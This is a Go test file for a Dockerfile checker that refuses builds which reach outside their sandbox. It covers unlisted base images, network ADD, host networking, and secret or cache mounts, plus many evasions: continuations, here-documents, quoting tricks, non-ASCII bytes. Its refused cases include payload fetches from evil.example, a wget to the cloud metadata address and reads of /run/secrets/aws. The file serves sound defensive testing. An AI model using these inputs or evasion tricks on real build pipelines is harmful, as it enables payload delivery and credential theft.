package dockerfile

import (
	"errors"
	"os"
	"path/filepath"
	"strings"
	"testing"
)

const (
	python = "docker.io/library/python:3.13-alpine@sha256:9ef1a599f863231c3d91e941389bfdc4a2d6070557243d54df1a4e57015b960e"
	golang = "docker.io/library/golang:1.26-alpine@sha256:" + "1111111111111111111111111111111111111111111111111111111111111111"
)

var bases = []string{python, golang}

func TestCheckAllowsOrdinaryDockerfiles(t *testing.T) {
	ok := map[string]string{
		"single stage": "FROM " + python + "\nWORKDIR /srv\nCOPY app.py .\nUSER 65532\nENTRYPOINT [\"python\", \"/srv/app.py\"]\n",
		"multi stage": "# build then copy\nFROM " + golang + " AS build\nWORKDIR /src\nCOPY . .\n" +
			"RUN --mount=type=tmpfs,target=/tmp CGO_ENABLED=0 go build -o /app .\n" +
			"FROM scratch\nCOPY --from=build /app /app\nCOPY --from=0 /etc/passwd /etc/passwd\nENTRYPOINT [\"/app\"]\n",
		"bind mount from an earlier stage": "FROM " + python + " AS deps\nRUN true\nFROM " + python + "\nRUN --mount=type=bind,from=deps,source=/usr,target=/mnt true\n",
		"stage used as a base":             "FROM " + python + " AS base\nRUN true\nFROM base\nCOPY app.py .\n",
		"lower-case keywords":              "from " + python + "\nrun true\n",
		"comment that looks like one":      "FROM " + python + "\n# syntax=this is only a comment after the first instruction\nRUN true\n",
		"continued RUN":                    "FROM " + python + "\nRUN echo one && \\\n    # a comment in the middle\n    echo two\n",
		"blank line in a continuation":     "FROM " + python + "\nRUN echo one && \\\n\n    echo two\n",
		"every instruction": "FROM " + python + " AS app\nARG VERSION=1\nLABEL org.example.version=$VERSION\nMAINTAINER someone\nENV MODE=test\n" +
			"WORKDIR /srv\nCOPY --chown=65532 app.py .\nVOLUME /data\nEXPOSE 8080\nSTOPSIGNAL SIGTERM\nSHELL [\"/bin/sh\", \"-c\"]\n" +
			"HEALTHCHECK --interval=30s CMD true\nonbuild run true\nUSER 65532\nCMD [\"serve\"]\nENTRYPOINT [\"python\", \"/srv/app.py\"]\n",
		"non-ASCII text in a label": "FROM " + python + "\nLABEL org.example.title=\"Fakturaübersicht für Café Zoë\"\r\nRUN true\r\n",
		"blanks after a backslash":  "FROM " + python + "\nRUN echo one && \\ \t \n\techo two\n",
		"space before the break":    "FROM " + python + "\nRUN apt-get update && \\\n    apt-get install -y curl\n",
		"space after the break":     "FROM " + python + "\nRUN apt-get update &&\\\n apt-get install -y curl\n",
		"a lone backslash":          "FROM " + python + "\nRUN true\n\\",
		"a label in any language":   "FROM " + python + "\nLABEL org.example.description=\"Rechnungen exportieren, à la carte, zażółć gęślą jaźń\"\n",
		"JSON forms":                "FROM " + python + "\nCOPY [\"app.py\", \"/srv/\"]\nADD [\"vendor.tar.gz\", \"/opt/\"]\nVOLUME [\"/data\"]\n",
		"local ADD":                 "FROM " + python + "\nADD vendor.tar.gz /opt/\n",
	}
	for name, content := range ok {
		if err := Check([]byte(content), bases); err != nil {
			t.Errorf("%s: refused: %v", name, err)
		}
	}
}

func TestCheckRefusesWhatReachesOutsideTheBuild(t *testing.T) {
	bad := map[string]struct{ content, want string }{
		"a base image that is not listed":                     {"FROM docker.io/library/alpine:latest\n", "not in the run spec's list"},
		"a listed image by tag instead of digest":             {"FROM docker.io/library/python:3.13-alpine\n", "not in the run spec's list"},
		"a private registry":                                  {"FROM registry.internal.example/base@sha256:" + strings.Repeat("2", 64) + "\n", "not in the run spec's list"},
		"a second stage from elsewhere":                       {"FROM " + python + " AS a\nFROM evil.example/x\nCOPY --from=a / /\n", "not in the run spec's list"},
		"a syntax directive":                                  {"# syntax=evil.example/frontend:latest\nFROM " + python + "\n", `parser directive "syntax"`},
		"an escape directive":                                 {"# escape=`\nFROM " + python + "\n", `parser directive "escape"`},
		"a directive after a blank line":                      {"\n#syntax = evil.example/frontend\nFROM " + python + "\n", "parser directive"},
		"a base image from a variable":                        {"ARG BASE=evil.example/x\nFROM ${BASE}\n", "uses a variable"},
		"a platform flag from a variable":                     {"ARG P=linux/amd64\nFROM --platform=$P " + python + "\n", "or a variable"},
		"a base image hidden by a continuation":               {"FROM \\\n  evil.example/x\n", "not in the run spec's list"},
		"lower-case from":                                     {"from evil.example/x\n", "not in the run spec's list"},
		"COPY from another image":                             {"FROM " + python + "\nCOPY --from=evil.example/tools /bin/x /bin/x\n", "from outside this build"},
		"COPY from a later stage index":                       {"FROM " + python + "\nCOPY --from=3 /x /x\n", "from outside this build"},
		"ADD of a URL":                                        {"FROM " + python + "\nADD https://evil.example/payload.sh /run.sh\n", "from the network"},
		"ADD of a git repository":                             {"FROM " + python + "\nADD git@github.com:evil/repo.git /src\n", "from the network"},
		"RUN with host networking":                            {"FROM " + python + "\nRUN --network=host wget http://169.254.169.254/\n", "--network=host"},
		"RUN with relaxed security":                           {"FROM " + python + "\nRUN --security=insecure true\n", "--security=insecure"},
		"RUN with a secret mount":                             {"FROM " + python + "\nRUN --mount=type=secret,id=aws cat /run/secrets/aws\n", `mount type "secret"`},
		"RUN with a cache mount":                              {"FROM " + python + "\nRUN --mount=type=cache,target=/root/.cache pip install -r requirements.txt\n", `mount type "cache" keeps files from one build`},
		"RUN with a cache mount in upper case":                {"FROM " + python + "\nRUN --mount=TYPE=Cache,target=/root/.cache true\n", `mount type "cache"`},
		"RUN with a quoted cache mount":                       {"FROM " + python + "\nRUN --mount=\"type=cache,target=/root/.cache\" true\n", "holds a quote"},
		"RUN with a cache mount quoted inside":                {"FROM " + python + "\nRUN --mount=ty\"pe\"=cache,target=/root/.cache true\n", "holds a quote"},
		"RUN with a single-quoted cache mount":                {"FROM " + python + "\nRUN --mount='type=cache,target=/root/.cache' true\n", "holds a quote"},
		"RUN with a backslash in a mount":                     {"FROM " + python + "\nRUN --mount=ty\\pe=cache,target=/root/.cache true\n", "backslash"},
		"RUN with a quoted secret mount":                      {"FROM " + python + "\nRUN --mount=\"type=secret,id=aws\" cat /run/secrets/aws\n", "holds a quote"},
		"RUN with a quoted flag name":                         {"FROM " + python + "\nRUN --mo\"unt\"=type=cache,target=/root/.cache true\n", "holds a quote"},
		"RUN with a mount without a type":                     {"FROM " + python + "\nRUN --mount=target=/root/.cache true\n", "must name its type once"},
		"RUN with a mount with two types":                     {"FROM " + python + "\nRUN --mount=type=bind,type=cache,target=/root/.cache true\n", "must name its type once"},
		"a cache mount after an empty continuation line":      {"FROM " + python + "\nRUN \\\n\n--mount=type=cache,target=/c sh -c 'echo planted > /c/out'\n", `mount type "cache"`},
		"a cache mount after a blank continuation line":       {"FROM " + python + "\nRUN \\\n   \t\n  --mount=type=cache,target=/c true\n", `mount type "cache"`},
		"a cache mount after a comment in a continuation":     {"FROM " + python + "\nRUN \\\n# a comment\n--mount=type=cache,target=/c true\n", `mount type "cache"`},
		"a cache mount from a build argument":                 {"FROM " + python + "\nARG X=type=cache,target=/c\nRUN --mount=type=bind,target=/unused,$X true\n", "or a variable"},
		"a cache mount from a braced build argument":          {"FROM " + python + "\nARG T=cache\nRUN --mount=type=${T},target=/c true\n", "or a variable"},
		"a base image after an empty continuation line":       {"FROM \\\n\nevil.example/x\n", "not in the run spec's list"},
		"an ADD URL after an empty continuation line":         {"FROM " + python + "\nADD \\\n\nhttps://evil.example/payload.sh /run.sh\n", "from the network"},
		"host networking after an empty continuation":         {"FROM " + python + "\nRUN \\\n\n--network=host wget http://169.254.169.254/\n", "--network=host"},
		"an ADD URL from a build argument":                    {"FROM " + python + "\nARG U=https://evil.example/x\nADD $U /x\n", "uses a variable"},
		"an ADD URL with quotes":                              {"FROM " + python + "\nADD htt\"ps\":/\"/\"evil.example/x /x\n", "from the network"},
		"COPY from a stage named by a build argument":         {"FROM " + python + "\nARG S=evil.example/tools\nCOPY --from=$S /bin/x /bin/x\n", "or a variable"},
		"COPY with a quoted flag":                             {"FROM " + python + "\nCOPY --from=\"evil.example/tools\" /bin/x /bin/x\n", "holds a quote"},
		"an unknown instruction":                              {"FROM " + python + "\n--mount=type=cache,target=/c\n", "not a Dockerfile instruction"},
		"ONBUILD of ONBUILD":                                  {"FROM " + python + "\nONBUILD ONBUILD RUN true\n", "not a Dockerfile instruction"},
		"RUN with an upper-case mount flag":                   {"FROM " + python + "\nRUN --MOUNT=type=cache,target=/c true\n", "is not allowed"},
		"RUN with a mount flag and no value":                  {"FROM " + python + "\nRUN --mount type=cache,target=/c true\n", "is not allowed"},
		"a no-break space after a backslash":                  {"FROM " + python + "\nRUN true \\\u00a0\nRUN --mount=type=cache,target=/c true\n", "U+00A0"},
		"a vertical tab after a backslash":                    {"FROM " + python + "\nRUN true \\\v\nRUN --mount=type=cache,target=/c true\n", "U+000B"},
		"a form feed after a backslash":                       {"FROM " + python + "\nRUN true \\\f\nRUN --mount=type=cache,target=/c true\n", "U+000C"},
		"a lone carriage return after a backslash":            {"FROM " + python + "\nRUN true \\\r\r\nRUN --mount=type=cache,target=/c true\n", "U+000D"},
		"an unpinned base hidden after a no-break space":      {"FROM " + python + "\nRUN true \\\u00a0\nFROM evil.example/x\n", "U+00A0"},
		"a zero-width space":                                  {"FROM " + python + "\nRUN\u200b --mount=type=cache,target=/c true\n", "U+200B"},
		"invalid UTF-8":                                       {"FROM " + python + "\nLABEL x=\xff\n", "not valid UTF-8"},
		"a cache mount split at a continuation":               {"FROM " + python + "\nRUN --mount=type=tmpfs,target=/t,\\\ntype=cache,target=/c/x true\n", "must name its type once"},
		"a base image split at a continuation":                {"FROM scratch\\\ny/x\n", "not in the run spec's list"},
		"a URL split at a continuation":                       {"FROM " + python + "\nADD https:\\\n//example.com/ /x\n", "from the network"},
		"a lone backslash at the end":                         {"FROM " + python + "\nRUN --mount=type=cache,target=/c true \\", `mount type "cache"`},
		"a numbered here-document in COPY":                    {"FROM " + python + "\nCOPY 0<<#EOF /x\nRUN true \\\n#EOF\nRUN --mount=type=cache,target=/c/hdcopy sh -c 'echo planted > /c/hdcopy/out'\n", "here-document"},
		"a numbered here-document in RUN":                     {"FROM " + python + "\nRUN cat 3<<EOF\nRUN true \\\nEOF\nRUN --mount=type=cache,target=/c/hdrun sh -c 'echo planted > /c/hdrun/out'\n", "here-document"},
		"a numbered here-document in RUN, comment terminator": {"FROM " + python + "\nRUN cat 3<<#EOF\nRUN true \\\n#EOF\nRUN --mount=type=cache,target=/c/hdrun sh -c 'echo planted > /c/hdrun/out'\n", "here-document"},
		"a numbered here-document in ADD":                     {"FROM " + python + "\nADD 0<<#EOF /x\nRUN true \\\n#EOF\nADD https://evil.example/payload.sh /run.sh\n", "here-document"},
		"a here-string":                                       {"FROM " + python + "\nRUN cat <<<hello\n", "here-string"},
		"a cache mount split at the byte 0xA0 of à":           {"FROM " + python + "\nRUN --mount=type=tmpfs,target=/tà--mount=type=cache,target=/c/a0 sh -c 'echo planted > /c/a0/out'\n", "only ASCII"},
		"a cache mount split at the byte 0x85 of ą":           {"FROM " + python + "\nRUN --mount=type=tmpfs,target=/tą--mount=type=cache,target=/c/n85 true\n", "only ASCII"},
		"host networking split at a byte of à":                {"FROM " + python + "\nRUN --mount=type=tmpfs,target=/tà--network=host wget http://example.com/\n", "only ASCII"},
		"COPY from an image split at a byte of à":             {"FROM " + python + "\nCOPY --chown=1à--from=evil.invalid/x /x /x\n", "only ASCII"},
		"a flag in a LABEL":                                   {"FROM " + python + "\nLABEL --mount=type=cache,target=/c x=1\n", "may read as a flag"},
		"an ADD URL with JSON escapes":                        {"FROM " + python + "\nADD [\"https:\\u002f\\u002fexample.com/\", \"/x\"]\n", "backslash"},
		"an ADD URL in JSON form":                             {"FROM " + python + "\nADD [\"https://example.com/\", \"/x\"]\n", "from the network"},
		"ADD in a JSON form that does not decode":             {"FROM " + python + "\nADD [https://example.com/, /x]\n", "not a list of strings"},
		"VOLUME in JSON form with an escape":                  {"FROM " + python + "\nVOLUME [\"/d\\u0061ta\"]\n", "backslash"},
		"a mount with two from keys":                          {"FROM " + python + " AS s0\nRUN true\nFROM " + python + "\nRUN --mount=type=bind,from=evil.invalid/x,from=s0,target=/y true\n", `names "from" more than once`},
		"a mount with a repeated key":                         {"FROM " + python + "\nRUN --mount=type=tmpfs,target=/a,target=/b true\n", `names "target" more than once`},
		"a mount from index 00":                               {"FROM " + python + " AS s0\nRUN true\nFROM " + python + "\nRUN --mount=type=bind,from=00,target=/y true\n", "outside this build"},
		"a mount from the current stage's index":              {"FROM " + python + "\nRUN true\nFROM " + python + "\nRUN --mount=type=bind,from=1,target=/y true\n", "outside this build"},
		"a mount from the current stage's name":               {"FROM " + python + " AS s0\nRUN --mount=type=bind,from=s0,target=/y true\n", "outside this build"},
		"a mount with an empty from":                          {"FROM " + python + "\nRUN --mount=type=bind,from=,target=/y true\n", "outside this build"},
		"COPY from index 00":                                  {"FROM " + python + " AS s0\nRUN true\nFROM " + python + "\nCOPY --from=00 /x /x\n", "outside this build"},
		"COPY from the current stage's name":                  {"FROM " + python + " AS s0\nCOPY --from=s0 /x /x\n", "outside this build"},
		"a stage name with capitals":                          {"FROM " + python + " AS Build\nRUN true\n", `stage name "Build" is not valid`},
		"a stage named in capitals, copied in lower case":     {"FROM " + python + " AS Alpine\nRUN true\nFROM " + python + "\nCOPY --from=alpine /x /x\n", `stage name "Alpine" is not valid`},
		"FROM a stage name in another case":                   {"FROM " + python + " AS build\nRUN true\nFROM Build\n", "not in the run spec's list"},
		"COPY from a stage name in another case":              {"FROM " + python + " AS build\nRUN true\nFROM " + python + "\nCOPY --from=BUILD /x /x\n", "outside this build"},
		"a mount from a stage name in another case":           {"FROM " + python + " AS build\nRUN true\nFROM " + python + "\nRUN --mount=type=bind,from=Build,target=/y true\n", "outside this build"},
		"a here-document":                                     {"FROM " + python + "\nRUN <<EOF\necho hi\nEOF\n", "here-document"},
		"RUN with an ssh mount":                               {"FROM " + python + "\nRUN --mount=type=ssh git clone git@github.com:x/y\n", `mount type "ssh"`},
		"RUN with a mount from another image":                 {"FROM " + python + "\nRUN --mount=type=bind,from=evil.example/x,target=/x true\n", "from outside this build"},
		"ONBUILD hiding an ADD":                               {"FROM " + python + "\nONBUILD ADD https://evil.example/x /x\n", "from the network"},
		"no FROM at all":                                      {"RUN true\n", "no FROM"},
		"an empty file":                                       {"", "no FROM"},
	}
	for name, tt := range bad {
		err := Check([]byte(tt.content), bases)
		if !errors.Is(err, ErrRefused) {
			t.Errorf("%s: err = %v, want ErrRefused", name, err)
			continue
		}
		if !strings.Contains(err.Error(), tt.want) {
			t.Errorf("%s: err = %q, want it to mention %q", name, err, tt.want)
		}
	}
}

func TestScratchNeedsNoListing(t *testing.T) {
	if err := Check([]byte("FROM scratch\nCOPY app /app\n"), nil); err != nil {
		t.Errorf("FROM scratch was refused: %v", err)
	}
}

// The demo's Dockerfiles are read as the controller reads them: the app and
// the tamper variant build, the variant with an unlisted base does not.
func TestTheDemoDockerfiles(t *testing.T) {
	for name, wantRefused := range map[string]bool{"app": false, "variants/tamper": false, "variants/badbase": true} {
		content, err := os.ReadFile(filepath.Join("..", "demo", name, "Dockerfile"))
		if err != nil {
			t.Fatal(err)
		}
		err = Check(content, []string{python})
		if got := errors.Is(err, ErrRefused); got != wantRefused || (err != nil && !got) {
			t.Errorf("%s: err = %v, want refused %v", name, err, wantRefused)
		}
	}
}
